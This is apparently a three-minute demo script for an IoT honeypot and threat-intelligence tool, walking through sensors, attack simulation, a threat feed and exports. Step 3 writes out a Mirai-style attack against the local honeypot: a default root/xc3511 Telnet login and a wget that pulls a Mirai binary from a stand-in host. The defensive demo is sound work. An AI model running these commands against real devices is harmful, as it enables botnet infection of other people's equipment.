# 3-minute demo script

1. **(0:00) Problem.** "IoT devices are recruited into botnets within minutes. We show what attackers do — and stop them."
2. **(0:20) Live Overview.** Point at the four running sensors (Telnet, real SSH, HTTP router, MQTT).
3. **(0:35) Real attack.** In a terminal: `telnet 127.0.0.1 2323`, login `root` / `xc3511`, run
   `uname -a`, `wget http://203.0.113.9/bins/mirai.arm7`, `/bin/busybox MIRAI`. The event appears instantly, classified
   *malware_drop*, mapped to T1105, Mirai flagged.
4. **(1:15) Scale it.** Click **▶ Run Attack Simulation → Full kill chain**. Events stream live; toasts show
   **auto-contained** attackers.
5. **(1:45) Threat Intel Feed.** Show kill-chain progression, the **campaign** clustered by shared payload host, top
   credentials (default-credential rate), ATT&CK coverage.
6. **(2:15) Share.** Download the firewall blocklist and the **STIX 2.1** bundle — "ready for a SIEM or TIP".
7. **(2:30) ML credibility.** Reports → *ML Diagnostics*: model comparison, confusion matrix, honest data caveat.
8. **(2:45) Close.** Auto-containment is enforced at the sockets; tests: 19 passing; Docker one-liner; roadmap = real data.
